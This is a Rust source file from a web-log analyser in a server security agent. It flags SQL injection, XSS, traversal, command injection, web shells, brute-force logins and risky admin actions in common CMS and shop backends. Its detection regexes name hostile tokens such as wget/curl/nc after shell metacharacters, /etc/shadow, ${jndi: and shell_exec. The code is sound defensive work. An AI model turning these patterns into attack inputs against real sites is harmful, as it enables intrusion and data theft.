/// The pattern check of agent 0.9.12 (path + whole query as one text) – only for regression tests and the replay tool
/// (`examples/weblog_replay.rs`), never called by the agent
#[doc(hidden)]
pub fn attack_pattern_0912(r: &Req) -> Option<&'static str> {
    static R: OnceLock<Vec<(&'static str, Regex)>> = OnceLock::new();
    let rules = R.get_or_init(|| {
        compile(vec![
            ("sqli", r"\bunion\b[\s(+/*]+(?:all[\s(+/*]+)?select\b|\binformation_schema\b|\b(?:sleep|benchmark|pg_sleep|extractvalue|updatexml)\s*\(|'\s*(?:or|and)\s+'?\w+'?\s*=\s*'?\w|\bwaitfor\s+delay\b|;\s*(?:drop|shutdown)\s".into()),
            ("xss", r"<\s*/?\s*script|<[^>]*\bon[a-z]{3,}\s*=|javascript\s*:|document\s*\.\s*(?:cookie|domain|write)|\balert\s*\(|<\s*(?:iframe|object|embed)\b".into()),
            ("traversal", r"(?:^|[^.])\.\.[/\\]|/etc/(?:passwd|shadow|group|hosts)\b|/proc/self/|\b(?:php|file|expect|phar|zip|data|glob)://|\\windows\\|boot\.ini".into()),
            ("command", r"(?:[;|`&]|\$\()\s*(?:id|uname|whoami|cat|ls|wget|curl|nc|ncat|bash|sh|python3?|perl|ping|nslookup|echo)\b|/bin/(?:ba|z|da|k)?sh\b|\$\{jndi:|\(\)\s*\{\s*:\s*;\s*\}".into()),
            ("code", r"\b(?:base64_decode|eval|assert|system|passthru|shell_exec|proc_open|popen|phpinfo|file_get_contents|fsockopen)\s*\(|<\?php|allow_url_include|auto_prepend_file".into()),
        ])
    });
    let q = url_decode(&url_decode(&r.query));
    let text = if q.is_empty() { url_decode(&r.path) } else { format!("{}?{q}", url_decode(&r.path)) };
    if let Some((k, _)) = rules.iter().find(|(_, re)| re.is_match(&text)) {
        return Some(k);
    }
    // Nikto probes the 404 handling first with `PUT /nikto-test-<random>.html` – even with a forged user agent, seconds before its
    // first plugin request (lab 10.12.2026: under load the scan reached its CGI paths only after 40 s)
    if r.path.to_ascii_lowercase().contains("/nikto-test-") {
        return Some("tool");
    }
    ua_tool().is_match(&r.ua).then_some("tool")
}

/// A risky action in the backend of a web application, recognised from method, path and query of a successful
/// request: (rule, base severity, application, action)
pub fn backend_action(r: &Req) -> Option<(&'static str, &'static str, &'static str, &'static str)> {
    let l = r.path.to_ascii_lowercase();
    let q = r.query.to_ascii_lowercase();
    let post = r.method == "POST";
    let ok = (200..300).contains(&r.status);
    let redirect = r.status == 302 || r.status == 303;
    let qp = |k: &str| q.split('&').any(|kv| kv == k);
    // WordPress (wp-admin answers a successful save with a redirect, the form with errors with 200)
    if l.ends_with("/wp-admin/user-new.php") && post && redirect {
        return Some(("web_admin_user_created", "high", "WordPress", "new user created"));
    }
    if (l.ends_with("/wp-json/wp/v2/users") || (l.ends_with("/index.php") || l == "/") && (q.contains("rest_route=/wp/v2/users") || q.contains("rest_route=%2fwp%2fv2%2fusers"))) && post && r.status == 201 {
        return Some(("web_admin_user_created", "high", "WordPress", "new user created via the REST API"));
    }
    if l.ends_with("/wp-admin/update.php") && post && ok && (qp("action=upload-plugin") || qp("action=upload-theme")) {
        return Some(("web_code_uploaded", "high", "WordPress", if qp("action=upload-plugin") { "plugin uploaded as ZIP" } else { "theme uploaded as ZIP" }));
    }
    if (l.ends_with("/wp-admin/plugin-editor.php") || l.ends_with("/wp-admin/theme-editor.php")) && post && (ok || redirect) {
        return Some(("web_code_uploaded", "high", "WordPress", "code edited in the built-in file editor"));
    }
    if l.ends_with("/wp-admin/plugins.php") && redirect && qp("action=activate") {
        return Some(("web_extension_enabled", "medium", "WordPress", "plugin activated"));
    }
    // Shopware 6 Admin API
    if l.starts_with("/api/") || l.contains("/api/_action/") {
        if post && (ok || r.status == 204) && l.ends_with("/_action/extension/upload") {
            return Some(("web_code_uploaded", "high", "Shopware", "extension uploaded as ZIP"));
        }
        if post && (ok || r.status == 204) && (l.contains("/_action/extension/install/") || l.contains("/_action/extension/activate/")) {
            return Some(("web_extension_enabled", "medium", "Shopware", "extension installed or activated"));
        }
        if post && (ok || r.status == 204) && (l.ends_with("/api/user") || l.ends_with("/api/acl-role")) {
            return Some(("web_admin_user_created", "high", "Shopware", if l.ends_with("/user") { "new admin user created" } else { "new admin role created" }));
        }
        if post && (ok || r.status == 204) && l.ends_with("/api/integration") {
            return Some(("web_admin_user_created", "high", "Shopware", "new API access (integration) created"));
        }
    }
    // Magento 2 (admin path is individual: /<admin>/admin/user/save/…)
    if post && (ok || redirect) {
        if l.contains("/admin/user/save") {
            return Some(("web_admin_user_created", "high", "Magento", "admin user saved"));
        }
        if l.contains("/admin/integration/save") {
            return Some(("web_admin_user_created", "high", "Magento", "API integration saved"));
        }
        if l.contains("/theme/design_config/save") {
            return Some(("web_skimmer_config", "high", "Magento", "design configuration saved (HTML head/footer – typical spot for card skimmers)"));
        }
        if l.contains("/admin/system_config/save/section/design") {
            return Some(("web_skimmer_config", "high", "Magento", "design configuration saved (HTML head/footer – typical spot for card skimmers)"));
        }
    }
    // Nextcloud
    if (l.contains("/ocs/v1.php/cloud/users") || l.contains("/ocs/v2.php/cloud/users")) && post && ok {
        return Some(if l.ends_with("/groups") || l.ends_with("/subadmins") {
            ("web_admin_user_created", "medium", "Nextcloud", "user added to a group")
        } else {
            ("web_admin_user_created", "medium", "Nextcloud", "new user created")
        });
    }
    if (l.ends_with("/settings/apps/enable") || l.contains("/ocs/v1.php/cloud/apps/") || l.contains("/ocs/v2.php/cloud/apps/")) && post && ok {
        return Some(("web_extension_enabled", "medium", "Nextcloud", "app enabled"));
    }
    None
}

fn web_process(comm: &str) -> bool {
    comm.starts_with("php") || matches!(comm, "apache2" | "httpd" | "nginx" | "lsphp" | "frankenphp" | "www-data")
}

impl Analyzer {
    pub const MAX_PER_MIN: u32 = 60;

    pub fn new(recent: Arc<RecentPhp>) -> Self {
        Analyzer { recent, probes: HashMap::new(), probes_since: Instant::now(), probes_urgent: false, probes_sure: false, handlers: apache_handlers(), fallback: HashMap::new(), redirects: HashMap::new(), fails: HashMap::new(), pending_wp: HashMap::new(), bf: HashMap::new(), roots: Vec::new(), sites: HashMap::new(), logins: tyrosd_source_auth::Aggregator::new(Duration::from_secs(300)), seen: HashMap::new(), budget: (Instant::now(), 0) }
    }

    fn once(&mut self, key: &str) -> bool {
        // the same report at most once per hour; at most MAX_PER_MIN reports per minute
        if self.seen.get(key).is_some_and(|t| t.elapsed() < Duration::from_secs(3600)) {
            return false;
        }
        if self.budget.0.elapsed() >= Duration::from_secs(60) {
            self.budget = (Instant::now(), 0);
        }
        if self.budget.1 >= Self::MAX_PER_MIN {
            return false;
        }
        self.budget.1 += 1;
        if self.seen.len() > 10_000 {
            self.seen.retain(|_, t| t.elapsed() < Duration::from_secs(3600));
        }
        self.seen.insert(key.to_string(), Instant::now());
        true
    }

    /// Domain for the longest matching webroot of a file
    fn site_for(&self, file: &str) -> Option<String> {
        self.sites
            .iter()
            .filter(|(root, _)| file.starts_with(&format!("{root}/")))
            .max_by_key(|(root, _)| root.len())
            .map(|(_, n)| n.clone())
    }

    /// Take over webroots and domains (from `docroots()`)
    pub fn set_sites(&mut self, sites: Vec<(String, String)>) {
        self.roots = sites.iter().map(|(r, _)| r.clone()).collect();
        self.roots.dedup();
        self.sites = sites.into_iter().filter(|(_, n)| !n.is_empty()).collect();
    }

    fn detection(rule: &str, severity: &str, title: &str, detail: String, key: String) -> Out {
        Out::Detect(Detection { rule: rule.into(), severity: severity.into(), title: title.into(), detail, key, ..Default::default() })
    }

    pub fn feed(&mut self, r: &Req, log: &str) -> Vec<Out> {
        self.feed_checked(r, log, attack_pattern(r))
    }

    /// `feed` with the result of `attack_pattern` already known (0.9.13: checked once per line, also used for the
    /// proxy share)
    pub fn feed_checked(&mut self, r: &Req, log: &str, attack: Option<&'static str>) -> Vec<Out> {
        let mut out = Vec::new();
        let ok = (200..300).contains(&r.status);
        let site = if r.vhost.is_empty() { String::new() } else { format!(" on {}", r.vhost) };
        let who = format!("{} {} {}{site} → {} ({})", r.ip, r.method, r.path, r.status, log);
        // request of the operator's own exposure check (fixed addresses, own User-Agent, GET): not scanner probing
        let own_check = outside::outside_check(r, attack);

        // 0. Decoy: secret address requested (credentials from the decoy file used) or decoy file retrieved
        if let Some((d, secret)) = decoy_hit(&r.path) {
            if self.once(&format!("decoy|{}|{}|{secret}", d.id, r.ip)) {
                out.push(if secret {
                    Self::detection("decoy_url", "critical", "Decoy address requested: credentials from the decoy file used",
                        format!("{who}
Decoy #{}", d.id), format!("decoy:{}", d.id))
                } else {
                    Self::detection("decoy_fetched", "low", "Decoy file fetched via the web (scanner)",
                        format!("{who}
Decoy #{}", d.id), format!("decoy:{}", d.id))
                });
            }
            return out;
        }

        // 1a. a newly created archive or dump is downloaded (L6): data leaving through the website
        if r.status == 200 && r.size >= ARCHIVE_MIN_BYTES && is_archive(&r.path) {
            if let Some((file, t, comm)) = self.recent.find(&r.path) {
                if self.once(&format!("archive|{file}|{}", r.ip)) {
                    let age_h = (now_s() - t) / 3600;
                    out.push(Self::detection(
                        "web_archive_downloaded",
                        "critical",
                        "Newly created archive downloaded from the website",
                        format!("{who}\nFile {file}, created {age_h} h ago{}\n{} MB served", if comm.is_empty() { String::new() } else { format!(" by {comm}") }, r.size / 1024 / 1024),
                        format!("{file}|{}", r.ip),
                    ));
                }
                return out;
            }
        }
        // 1. a newly created PHP file is requested
        if ok && is_php(&r.path) {
            if let Some((file, t, comm)) = self.recent.find(&r.path) {
                if self.once(&format!("new_php|{file}|{}", r.ip)) {
                    let by_web = web_process(&comm);
                    let age_h = (now_s() - t) / 3600;
                    out.push(Self::detection(
                        "web_new_php_accessed",
                        if by_web { "critical" } else { "high" },
                        "Newly created PHP file is being requested (web shell?)",
                        format!("{who}\nFile {file}, created {age_h} h ago{}", if comm.is_empty() { String::new() } else { format!(" by {comm}") }),
                        format!("{file}|{}", r.ip),
                    ));
                }
            }
        }
        // 2. POST to PHP in upload/media directories
        if r.method == "POST" && ok && is_php(&r.path) && in_upload_dir(&r.path) && self.once(&format!("post_upload|{}|{}", r.path, r.ip)) {
            out.push(Self::detection("web_post_php_upload_dir", "high", "POST to a PHP file in the upload folder", who.clone(), format!("{}|{}", r.path, r.ip)));
        }
        // 3. sensitive file served – only if it really exists on disk. Many applications
        //    (WordPress, Laravel, shops) serve the home page with 200 for every unknown address;
        //    that is not a data leak.
        if r.status == 200 && r.size > 0 && matches!(r.method.as_str(), "GET" | "HEAD" | "POST") {
            if let Some(what) = sensitive(&r.path) {
                // status pages only if the module is loaded and the response is not the website's usual
                // fallback page (apps behind a proxy answer every address with their home page)
                let handler = match r.path.as_str() {
                    "/server-status" => self.handlers.0,
                    "/server-info" => self.handlers.1,
                    _ => false,
                } && !self.is_fallback(r);
                let file = if handler || self.roots.is_empty() { None } else { locate(&self.roots, &r.path) };
                // 0.9.18 (A1): a catch-all answers every address with the same tiny placeholder and 200 – a response of
                // less than 1 % of a file of 4 KiB or more AND less than 1 KiB in absolute terms is not that file (a
                // partial transfer is status 206 and never reaches this rule); compressed dumps stay far above this ratio.
                // Review B2: larger partial answers (aborted downloads: web servers log status 200 with the bytes sent)
                // stay a real hit; the exposure check of tyrosec itself (it reads only the first bytes) never counts as
                // placeholder; a suspected placeholder is reported as "info" (once per website and size) instead of dropped.
                let small = file.as_ref().is_some_and(|(_, sz)| *sz >= TRUNCATED_MIN_FILE && r.size.saturating_mul(100) < *sz);
                let truncated = !handler && !own_check && small && r.size < PLACEHOLDER_MAX_BYTES && placeholder_candidate(&r.path);
                let partial = !handler && !own_check && small && !truncated;
                let mut placeholder_note = None;
                if truncated {
                    if !self.is_fallback(r) && self.once(&format!("sensitive_ph|{}|{}", r.vhost, r.path)) {
                        let (f, sz) = file.clone().unwrap_or_default();
                        placeholder_note = Some(format!(
                            "{what}\nPossible placeholder (catch-all page), not a data leak: {} of {sz} bytes served – an aborted download of the file would look the same\nFile on the server: {f}\nRequest: {} {} → {}, {} bytes served\nFrom: {}\nLog: {log}",
                            r.size, r.method, r.path, r.status, r.size, r.ip
                        ));
                    }
                }
                let file = if truncated { None } else { file };
                let real = handler || file.is_some();
                if !real && !self.roots.is_empty() {
                    self.note_fallback(r);
                    if !own_check {
                        self.probe(r); // not a real data leak: statistics only
                    }
                }
                if let Some(d) = placeholder_note {
                    out.push(Self::detection("web_sensitive_file_served", "info", "Sensitive file address answered with a possible placeholder", d, format!("{}|{}", r.vhost, r.path)));
                }
                if (real || self.roots.is_empty()) && self.once(&format!("sensitive|{}|{}", r.vhost, r.path)) {
                    let mut d = format!("{what}\n");
                    // website: from the log (vhost_combined), otherwise from the configuration for the file's webroot
                    let site = if !r.vhost.is_empty() {
                        Some(r.vhost.clone())
                    } else {
                        file.as_ref().and_then(|(f, _)| self.site_for(f)).map(|n| format!("{n} (according to the web server configuration)"))
                    };
                    if let Some(s) = &site {
                        d.push_str(&format!("Website: {s}\n"));
                    }
                    match &file {
                        Some((f, sz)) => {
                            let dir = f.rsplit_once('/').map(|(d, _)| d).filter(|d| !d.is_empty()).unwrap_or("/");
                            d.push_str(&format!("File on the server: {f} ({sz} bytes)\nDirectory: {dir}\n"));
                        }
                        None if !handler => d.push_str("File on the server: not checked (web root unknown)\n"),
                        None => {}
                    }
                    d.push_str(&format!("Request: {} {} → {}, {} bytes served\n", r.method, r.path, r.status, r.size));
                    if partial {
                        let sz = file.as_ref().map_or(0, |f| f.1);
                        d.push_str(&format!("Only {} of {sz} bytes served – possibly an aborted download of the file\n", r.size));
                    }
                    if own_check {
                        d.push_str(&format!("Request of the tyrosec exposure check (User-Agent {}) – the file is really reachable from outside\n", r.ua));
                    }
                    d.push_str(&format!("From: {}\nLog: {log}", r.ip));
                    out.push(Self::detection(
                        "web_sensitive_file_served",
                        if real { "high" } else { "medium" },
                        "Sensitive file served publicly",
                        d,
                        format!("{}|{}", r.vhost, r.path),
                    ));
                }
            }
        }
        // 3b. debug/administration tool answers a request (2xx, not the site's fallback page): reachable by anyone
        if ok && r.size > 0 && matches!(r.method.as_str(), "GET" | "HEAD" | "POST") && !self.is_fallback(r) {
            if let Some((what, sev)) = exposed_tool(&r.path) {
                if self.once(&format!("tool|{}|{what}", r.vhost)) {
                    out.push(Self::detection(
                        "web_sensitive_file_served",
                        sev,
                        "Debug or administration page reachable from outside",
                        format!(
                            "{what}\nRequest: {} {} → {}, {} bytes served\n{}From: {}\nLog: {log}",
                            r.method,
                            r.path,
                            r.status,
                            r.size,
                            if own_check { format!("Request of the tyrosec exposure check (User-Agent {})\n", r.ua) } else { String::new() },
                            r.ip
                        ),
                        format!("{}|{what}", r.vhost),
                    ));
                }
            }
        }
        // Probing: attack patterns (any status – an attack answered with 200 is still an attack), scanner paths and
        // non-existent PHP files (4xx) count only for the statistics
        if let Some(kind) = attack {
            self.probe_attack(r, kind);
        } else if own_check {
            // exposure check of the central server (outside.rs): neither statistics nor measure evidence
        } else if (400..500).contains(&r.status) && sensitive(&r.path).is_none() && (scanner_path(&r.path) || (r.status == 404 && is_php(&r.path))) {
            self.probe(r);
        } else if (400..500).contains(&r.status) && sensitive(&r.path).is_some() {
            self.probe(r);
        } else if (300..400).contains(&r.status) && (sensitive(&r.path).is_some() || scanner_path(&r.path)) {
            // the site redirects everything unknown (www redirect, 404-to-home plugin): scanner paths still count –
            // otherwise such scans stay invisible
            self.probe(r);
        } else if ok && installer_path(&r.path) && matches!(r.method.as_str(), "GET" | "HEAD" | "POST") {
            // answered (2xx) call of a web installer: the central server checks whether the site is already installed
            self.probe_installer(r);
        }
        if !own_check {
            self.note_login_attempt(r);
        }
        // 4. WordPress login: POST wp-login.php → 302 = success, 200 = wrong password; xmlrpc = attempt.
        // Exception: the website also redirects other requests with an equally sized 302 response – then the login's 302
        // is not a login but the general redirect (counts as an attempt). WordPress itself redirects with an empty body
        // after a successful login.
        let lp = r.path.to_ascii_lowercase();
        // confirmation of a pending WordPress login: the dashboard is served to the same IP
        if r.status == 200 && r.method == "GET" && lp.contains("/wp-admin") && !lp.ends_with(".css") && !lp.ends_with(".js") {
            if let Some((t, e)) = self.pending_wp.remove(&r.ip) {
                if t.elapsed() <= WP_CONFIRM {
                    out.extend(self.logins.push(e).into_iter().map(Out::Login));
                } else {
                    self.unconfirmed(e, &mut out);
                }
            }
        }
        let wp_login = lp.ends_with("/wp-login.php") && r.method == "POST" && (r.query.is_empty() || r.query.contains("action=login"));
        let xmlrpc = lp.ends_with("/xmlrpc.php") && r.method == "POST";
        let site_key = if r.vhost.is_empty() { log.to_string() } else { r.vhost.clone() };
        if r.status == 302 && !wp_login && !lp.contains("/wp-admin") && r.size > 0 {
            if self.redirects.len() < 500 || self.redirects.contains_key(&site_key) {
                let v = self.redirects.entry(site_key.clone()).or_default();
                if !v.iter().any(|s| s.abs_diff(r.size) <= 64) {
                    if v.len() >= 8 {
                        v.remove(0);
                    }
                    v.push(r.size);
                }
            }
        }
        if wp_login || xmlrpc {
            let generic = r.size > 0 && self.redirects.get(&site_key).is_some_and(|v| v.iter().any(|s| s.abs_diff(r.size) <= 64));
            // WordPress answers a successful login with a redirect without body; a 302 with a rendered page (shop or
            // CMS redirecting every unknown address) is never a WordPress login – also right after an agent restart,
            // before `redirects` has learned the site's redirect size (27.11.2026: scanner on a site without WordPress
            // counted as successful login after the update)
            let success = wp_login && r.status == 302 && !generic && r.size <= 512;
            let e = LoginEvent {
                service: "wordpress".into(),
                success,
                user: if r.vhost.is_empty() { "?".into() } else { r.vhost.clone() },
                ip: r.ip.clone(),
                method: if xmlrpc { "xmlrpc".into() } else { "password".into() },
                count: 1,
                first_ts_ns: now_s() * 1_000_000_000,
                ..Default::default()
            };
            if success {
                // wait for /wp-admin (see `pending_wp`); a still pending older candidate of this IP counts as an attempt
                if self.pending_wp.len() < 1000 || self.pending_wp.contains_key(&r.ip) {
                    if let Some((_, old)) = self.pending_wp.insert(r.ip.clone(), (Instant::now(), e)) {
                        self.unconfirmed(old, &mut out);
                    }
                } else {
                    self.unconfirmed(e, &mut out);
                }
            } else {
                if (wp_login && (r.status == 200 || r.status == 302)) || xmlrpc {
                    out.extend(self.logins.push(e).into_iter().map(Out::Login));
                }
                self.note_fail(&r.ip);
            }
        }
        // 5. risky backend action (package C)
        if let Some((rule, sev, app, what)) = backend_action(r) {
            let fails = self.fails.get(&r.ip).filter(|(_, t)| t.elapsed() < Duration::from_secs(3600)).map(|(n, _)| *n).unwrap_or(0);
            let site_name = if r.vhost.is_empty() { log.to_string() } else { r.vhost.clone() };
            if self.once(&format!("backend|{rule}|{site_name}|{}|{what}", r.ip)) {
                let after_bf = fails >= 5;
                let mut d = format!("Application: {app}\nAction: {what}\nWebsite: {site_name}\nRequest: {} {}{} → {}\nFrom: {}", r.method, r.path,
                    if r.query.is_empty() { String::new() } else { format!("?{}", r.query) }, r.status, r.ip);
                if after_bf {
                    d.push_str(&format!("\nThis IP had {fails} failed logins in the last hour – a successful break-in after brute force?"));
                }
                d.push_str(&format!("\nLog: {log}"));
                out.push(Self::detection(rule, if after_bf { "critical" } else { sev }, &format!("{app}: {what}{}", if site.is_empty() { String::new() } else { site.clone() }), d,
                    format!("{site_name}|{}|{what}", r.ip)));
            }
        }
        out
    }

    /// unconfirmed WordPress login → attempt (failed)
    fn unconfirmed(&mut self, mut e: LoginEvent, out: &mut Vec<Out>) {
        e.success = false;
        let ip = e.ip.clone();
        out.extend(self.logins.push(e).into_iter().map(Out::Login));
        self.note_fail(&ip);
    }

    fn note_fail(&mut self, ip: &str) {
        if self.fails.len() >= 5000 {
            self.fails.retain(|_, (_, t)| t.elapsed() < Duration::from_secs(3600));
            if self.fails.len() >= 5000 {
                return;
            }
        }
        let e = self.fails.entry(ip.to_string()).or_insert((0, Instant::now()));
        if e.1.elapsed() >= Duration::from_secs(3600) {
            *e = (0, Instant::now());
        }
        e.0 += 1;
    }

    fn note_fallback(&mut self, r: &Req) {
        if self.fallback.len() >= 500 && !self.fallback.contains_key(&r.vhost) {
            return;
        }
        let v = self.fallback.entry(r.vhost.clone()).or_default();
        if !v.iter().any(|s| s.abs_diff(r.size) <= 64) {
            if v.len() >= 8 {
                v.remove(0);
            }
            v.push(r.size);
        }
    }

    /// Response size matches this website's fallback page (±64 bytes, e.g. changing CSRF token)
    fn is_fallback(&self, r: &Req) -> bool {
        self.fallback.get(&r.vhost).is_some_and(|v| v.iter().any(|s| s.abs_diff(r.size) <= 64))
    }

    fn probe(&mut self, r: &Req) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return; // limit memory
        }
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n += 1;
        if e.paths.len() < 20 || e.paths.contains_key(&r.path) {
            e.paths.entry(r.path.chars().take(120).collect()).or_default().note(r, false);
        }
        if e.n == PROBES_URGENT {
            self.probes_urgent = true;
        }
    }

    /// Login brute force (0.9.17): `BF_MIN` weighted attempts of one IP on login addresses within `BF_WINDOW` → one mark
    /// `[attack:bruteforce] <address>` in the probing statistics (the central server turns it into an alarm, at most once
    /// an hour per IP; new rule: trial run first). The IP is then quiet for an hour.
    fn note_login_attempt(&mut self, r: &Req) {
        let Some(w) = login_attempt(r) else { return };
        if !self.bf.contains_key(&r.ip) && self.bf.len() >= BF_MAX_IPS {
            self.bf.retain(|_, (t, _, done)| t.elapsed() < if *done { Duration::from_secs(3600) } else { BF_WINDOW });
            if self.bf.len() >= BF_MAX_IPS {
                return;
            }
        }
        let e = self.bf.entry(r.ip.clone()).or_insert_with(|| (Instant::now(), 0, false));
        if e.2 {
            if e.0.elapsed() < Duration::from_secs(3600) {
                return;
            }
            *e = (Instant::now(), 0, false);
        } else if e.0.elapsed() >= BF_WINDOW {
            *e = (Instant::now(), 0, false);
        }
        e.1 = e.1.saturating_add(w);
        if e.1 >= BF_MIN {
            *e = (Instant::now(), e.1, true);
            let n = e.1;
            self.probe_bruteforce(r, n);
        }
    }

    /// Mark for the statistics, kept even if the IP already has 20 paths (a path of a scanner makes room), not `sure`
    fn probe_bruteforce(&mut self, r: &Req, n: u32) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return;
        }
        let key: String = format!("[attack:bruteforce] {}", r.path).chars().take(120).collect();
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n = e.n.saturating_add(n);
        if e.paths.len() >= 20 && !e.paths.contains_key(&key) {
            if let Some(k) = e.paths.iter().filter(|(_, s)| !s.inst && !s.bf).min_by_key(|(_, s)| s.n).map(|(k, _)| k.clone()) {
                e.paths.remove(&k);
            }
        }
        if e.paths.len() < 20 || e.paths.contains_key(&key) {
            let st = e.paths.entry(key).or_default();
            st.note(r, false);
            st.n = n;
            st.bf = true;
        }
        self.probes_urgent = true;
    }

    /// Answered request to a web installer: counted like probing, but the path is kept even if the IP already has 20 paths
    /// (the oldest, least frequent one makes room), marked `inst` (not `sure`: that would trigger the web-scanner measure)
    /// and the statistics go out soon
    fn probe_installer(&mut self, r: &Req) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return;
        }
        let key: String = r.path.chars().take(120).collect();
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n += 1;
        if e.paths.len() >= 20 && !e.paths.contains_key(&key) {
            if let Some(k) = e.paths.iter().filter(|(_, s)| !s.inst).min_by_key(|(_, s)| s.n).map(|(k, _)| k.clone()) {
                e.paths.remove(&k);
            }
        }
        if e.paths.len() < 20 || e.paths.contains_key(&key) {
            let st = e.paths.entry(key).or_default();
            st.note(r, false);
            st.inst = true;
        }
        self.probes_urgent = true;
    }

    /// Attack attempt: counted like probing, path marked "[attack:<kind>] path?query" (the central server recognises the
    /// marker), statistics go out soon – at once for an unambiguous attempt (B8, `unambiguous_attack`)
    fn probe_attack(&mut self, r: &Req, kind: &str) {
        if self.probes.len() >= 5000 && !self.probes.contains_key(&r.ip) {
            return;
        }
        let sure = unambiguous_attack(r, kind);
        let q = if r.query.is_empty() { String::new() } else { format!("?{}", r.query) };
        let key: String = format!("[attack:{kind}] {}{q}", r.path).chars().take(120).collect();
        let e = self.probes.entry(r.ip.clone()).or_default();
        e.n += 1;
        e.sure += sure as u32;
        e.att = e.att.saturating_add(1);
        // an attack mark is never dropped because scanner paths already filled the 20 slots: the least frequent plain path makes room
        if e.paths.len() >= 20 && !e.paths.contains_key(&key) {
            if let Some(k) = e.paths.iter().filter(|(k, s)| !k.starts_with("[attack:") && !s.inst && !s.bf).min_by_key(|(_, s)| s.n).map(|(k, _)| k.clone()) {
                e.paths.remove(&k);
            }
        }
        if e.paths.len() < 20 || e.paths.contains_key(&key) {
            e.paths.entry(key).or_default().note(r, sure);
        }
        self.probes_urgent = true;
        self.probes_sure |= sure;
    }

    /// Statistics of the last 10 minutes (severity "info": the server does not raise an alarm from it).
    /// Per path: `[path, count, {"st": {status: count}, "b": [min, max bytes], "sure": true}]` (B7/B8, 0.9.15 – readers of
    /// older agents use the first two elements only); per IP `"sure"`: unambiguous attack attempts, `"att"`: all attack requests (m1_att, optional).
    fn probe_stats(&mut self, force: bool) -> Option<Out> {
        let since = self.probes_since.elapsed();
        let due = since >= Duration::from_secs(600) || (self.probes_urgent && since >= PROBES_EARLY) || (self.probes_sure && since >= PROBES_SURE);
        if self.probes.is_empty() || (!force && !due) {
            return None;
        }
        self.probes_urgent = false;
        self.probes_sure = false;
        let window = self.probes_since.elapsed().as_secs();
        self.probes_since = Instant::now();
        let mut ips: Vec<(String, Probe)> = std::mem::take(&mut self.probes).into_iter().collect();
        let total: u32 = ips.iter().map(|(_, p)| p.n).sum();
        ips.sort_by(|a, b| b.1.sure.cmp(&a.1.sure).then(b.1.n.cmp(&a.1.n)));
        let list: Vec<serde_json::Value> = ips
            .into_iter()
            .take(200)
            .map(|(ip, pr)| {
                let mut p: Vec<(String, PathStat)> = pr.paths.into_iter().collect();
                // unambiguous attempts first, so they are among the 8 paths sent
                // tie: an attack mark goes before plain scanner paths (HashMap order is random, equal counts used to decide by chance),
                // then by key so the result never depends on the hash order
                p.sort_by(|a, b| {
                    (b.1.inst, b.1.bf).cmp(&(a.1.inst, a.1.bf)).then(b.1.sure.cmp(&a.1.sure)).then(b.0.starts_with("[attack:").cmp(&a.0.starts_with("[attack:"))).then(b.1.n.cmp(&a.1.n)).then_with(|| a.0.cmp(&b.0))
                });
                let paths: Vec<serde_json::Value> = p.into_iter().take(8).map(|(k, s)| serde_json::json!([k, s.n, s.json()])).collect();
                let mut v = serde_json::json!({ "ip": ip, "n": pr.n, "paths": paths });
                if pr.sure > 0 {
                    v["sure"] = pr.sure.into();
                }
                // m1_att: number of all attack requests of this IP in the window (the central server never counts less than the marks)
                if pr.att > 0 {
                    v["att"] = pr.att.into();
                }
                v
            })
            .collect();
        let detail = serde_json::json!({ "window_s": window, "total": total, "ips": list }).to_string();
        Some(Self::detection("web_probes", "info", "Scanner probing", detail, format!("probes|{}", now_s())))
    }

    pub fn flush(&mut self, force: bool) -> Vec<Out> {
        let mut out = Vec::new();
        let expired: Vec<String> = self.pending_wp.iter().filter(|(_, (t, _))| force || t.elapsed() > WP_CONFIRM).map(|(k, _)| k.clone()).collect();
        for ip in expired {
            if let Some((_, e)) = self.pending_wp.remove(&ip) {
                self.unconfirmed(e, &mut out);
            }
        }
        out.extend(self.logins.flush(force).into_iter().map(Out::Login));
        out.extend(self.probe_stats(force));
        out
    }
}

/// Look up a URL path in the webroots → (file path, size). Only real files, no "..".
pub fn locate(roots: &[String], url_path: &str) -> Option<(String, u64)> {
    let rel = url_path.trim_start_matches('/');
    if rel.is_empty() || rel.split('/').any(|c| c == ".." || c == ".") {
        return None;
    }
    roots.iter().find_map(|r| {
        let p = std::path::Path::new(r).join(rel);
        let m = std::fs::metadata(&p).ok()?;
        (m.is_file() || m.is_dir()).then(|| (p.to_string_lossy().into_owned(), if m.is_file() { m.len() } else { 0 }))
    })
}

/// Webroots with domain(s) from nginx/Apache configuration and panel default paths → [(webroot, domains)].
pub fn docroots() -> Vec<(String, String)> {
    let mut files = Vec::new();
    for d in ["/etc/nginx/sites-enabled", "/etc/nginx/conf.d", "/etc/apache2/sites-enabled", "/etc/httpd/conf.d", "/etc/httpd/sites-enabled"] {
        if let Ok(rd) = std::fs::read_dir(d) {
            files.extend(rd.flatten().map(|e| e.path()));
        }
    }
    files.extend(["/etc/nginx/nginx.conf", "/etc/httpd/conf/httpd.conf", "/etc/apache2/apache2.conf"].map(std::path::PathBuf::from));
    let mut out: Vec<(String, String)> = Vec::new();
    for f in files.iter().take(500) {
        let Ok(s) = std::fs::read_to_string(f) else { continue };
        out.extend(parse_sites(&s));
    }
    // 0.9.14: web servers installed outside the standard paths (own build under /opt, /usr/local …): webroots and
    // domains from the configuration of the running server
    out.extend(servers::cached().sites);
    // Plesk: /var/www/vhosts/<domain>/httpdocs
    if let Ok(rd) = std::fs::read_dir("/var/www/vhosts") {
        for d in rd.flatten() {
            let dom = d.file_name().to_string_lossy().into_owned();
            out.push((d.path().join("httpdocs").to_string_lossy().into_owned(), if dom.contains('.') { dom } else { String::new() }));
        }
    }
    out.push(("/var/www/html".into(), String::new()));
    out.retain(|(p, _)| std::path::Path::new(p).is_dir());
    // the same webroot several times: prefer the entry with a domain
    out.sort_by(|a, b| a.0.cmp(&b.0).then(b.1.len().cmp(&a.1.len())));
    out.dedup_by(|a, b| a.0 == b.0);
    out.truncate(500);
    out
}

/// Only the webroots (for tests and simple callers)
pub fn parse_roots(conf: &str) -> Vec<String> {
    parse_sites(conf).into_iter().map(|(r, _)| r).collect()
}

/// Per `server { … }` (nginx) or `<VirtualHost>` (Apache): `root`/`DocumentRoot` with `server_name`/`ServerName`/`ServerAlias`.
/// Paths with variables and placeholder names (`_`, `localhost`) are skipped.
